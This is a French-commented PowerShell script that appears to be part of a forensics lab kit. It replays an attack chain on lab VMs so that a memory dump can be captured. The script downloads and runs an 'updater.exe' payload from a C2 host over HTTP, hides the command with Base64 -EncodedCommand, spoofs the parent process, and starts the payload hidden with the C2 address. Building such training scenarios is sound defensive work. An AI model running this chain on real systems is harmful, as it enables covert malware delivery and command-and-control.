#Requires -Version 5.1
<#
.SYNOPSIS
  Rejoue la chaîne bénigne : Parent (Word) → PowerShell EncodedCommand → updater.exe → C2.
.DESCRIPTION
  Prérequis :
    - c2-listener.py démarré (HTTP + TCP)
    - 01-stage.ps1 exécuté (dossier + clé Run)
    - payload-stub.cs compilé en updater.exe (ou SourcePayload fourni à 01-stage)
    - parent-spawn.exe compilé (pour la filiation winword→powershell dans pstree)
    - 03-inject.ps1 déjà lancé (notepad avec région RWX)

  Laisser ce script TOURNER pendant 04-capture.ps1.

  Valeurs par défaut alignées sur les VM KVM locales : victime 11.0.0.231 (ratz),
  C2 11.0.0.180 (mdfk-zeus). Office n'étant pas installé sur la VM du lab, le parent
  par défaut est explorer.exe (voir docs/build-the-dump.md, section KVM).
#>
param(
  [string]$C2Ip        = "11.0.0.180",
  [int]   $C2Port      = 8443,
  [int]   $HttpPort    = 8080,
  [string]$ParentExe   = "explorer.exe",
  [string]$PayloadName = "updater.exe",
  [string]$ParentSpawn = ".\parent-spawn.exe",
  [switch]$SkipDownload
)

$ErrorActionPreference = "Stop"
$payloadDir = Join-Path $env:APPDATA "Microsoft\Updater"
$payload    = Join-Path $payloadDir $PayloadName
New-Item -ItemType Directory -Force -Path $payloadDir | Out-Null

# Script intérieur (sera encodé UTF-16LE → Base64, comme un vrai -EncodedCommand).
$dl = if ($SkipDownload) { "" } else {
  "try { Invoke-WebRequest -Uri 'http://$C2Ip`:$HttpPort/$PayloadName' -OutFile `$out -UseBasicParsing -TimeoutSec 10 } catch {}"
}
$inner = @"
`$ErrorActionPreference='SilentlyContinue'
`$dir=Join-Path `$env:APPDATA 'Microsoft\Updater'; New-Item -ItemType Directory -Force -Path `$dir|Out-Null
`$out=Join-Path `$dir '$PayloadName'
$dl
if(-not(Test-Path `$out)){throw 'charge utile manquante — relancez 01-stage.ps1'}
Start-Process -FilePath `$out -ArgumentList '$C2Ip','$C2Port' -WindowStyle Hidden
"@
$b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($inner))
Write-Host "[*] EncodedCommand (60 premiers car.) : $($b64.Substring(0,[Math]::Min(60,$b64.Length)))..."

# Parent : explorer.exe est toujours présent ; notepad.exe sert de repli.
$pCmd = Get-Command $ParentExe -ErrorAction SilentlyContinue
if (-not $pCmd) {
  Write-Warning "$ParentExe introuvable — repli notepad.exe. Mettez à jour flags.json (PARENT) si besoin."
  $ParentExe = "$env:SystemRoot\System32\notepad.exe"
}
$parent = Start-Process -FilePath $ParentExe -PassThru -WindowStyle Minimized
Start-Sleep -Seconds 1
Write-Host "[+] Parent : $($parent.ProcessName) PID=$($parent.Id)"

$psExe  = "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe"
$psArgs = "-NoProfile -WindowStyle Hidden -EncodedCommand $b64"

if (Test-Path $ParentSpawn) {
  Write-Host "[*] Filiation via parent-spawn.exe"
  & $ParentSpawn $parent.Id $psExe $psArgs
  if ($LASTEXITCODE -ne 0) { Write-Warning "parent-spawn a échoué — lancement classique (parent = ce script)" }
} else {
  Write-Warning "parent-spawn.exe absent : powershell aura pour parent ce processus (compilez parent-spawn.cs)."
  Start-Process -FilePath $psExe -ArgumentList $psArgs -WindowStyle Hidden | Out-Null
}

Write-Host "[*] Chaîne lancée. Laissez tourner, vérifiez la connexion C2, puis capturez."
while ($true) {
  $up = Get-Process -Name ([IO.Path]::GetFileNameWithoutExtension($PayloadName)) -ErrorAction SilentlyContinue
  $msg = if ($up) { "$PayloadName PID=$((($up|Select -First 1).Id))" } else { "charge utile pas encore visible" }
  Write-Host ("[{0}] {1}" -f (Get-Date -Format HH:mm:ss), $msg)
  Start-Sleep -Seconds 10
}
